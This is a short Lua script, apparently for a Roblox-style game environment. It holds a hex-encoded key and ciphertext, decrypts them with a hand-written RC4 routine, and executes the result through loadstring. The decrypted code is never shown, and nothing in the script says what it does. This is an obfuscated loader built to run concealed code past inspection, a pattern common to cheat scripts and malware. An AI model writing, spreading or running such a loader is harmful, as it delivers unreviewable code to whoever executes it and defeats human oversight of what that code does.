--[[ ⚓ El Capitan on top ]]
local k="6892bbf1faa04f9bf814653e1de0f359d22f715be3ef0d837b43b89429e34869"
local d="180fca73cd1a0c64ffa653f27e8cc27c81e37d64d3318d2a9729e24c2570a7de7997d980f230e0cf196964231666a936492f2f96f8bc0ea279c87a5b242396ea60d8e4b6e436b6920288a8e6990611b610bdb2230de82a690200050ac43dd05b3c432c2dfa8a1007cdd03b506c42354633f0d998bb20a4a3a3bc1cee11b09c6dfc0c6f0ac3f4fafb0b6a86de17ee535f6e4211f12528b13705127b211fbad0f5a44fd1068170990d4678661d9241382923925024850fc7c15a9563dcd76be02fbb2efe3531643ce501b6f07eabac9464eb7b7bf60baff011682d06f03737e69e1c16a203c792268f92bcca039b3d392c14f7ed156a62e27777bc779b5678a511fdd9cb88b8c1025416cf86713317e4a7e4af3bca196ebde04edc193e1dd2b0ea1d48a338df6ffcf07c42e522a500b1177dac64434e2f324c4fec1db8f6f8632dfd62ccd36492627a6c37922f9781088505fc2e34114ec1daeca7a5a1498d7b1563795afb620605929f665ea526a81d99151ebf8dc306b1e3683b4702b0435da553fa4a58e59794918ed45e7b699e287de0958d8a7a978dc2c36580a7ad43df2de719dbd341b94e060674fdd6095865c052019f46b43f2177912feb50c1582f8a0de5135a0cbbd27e6431d05c4ac4186e492338a911d795fcdff64e373149549ca5134c"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
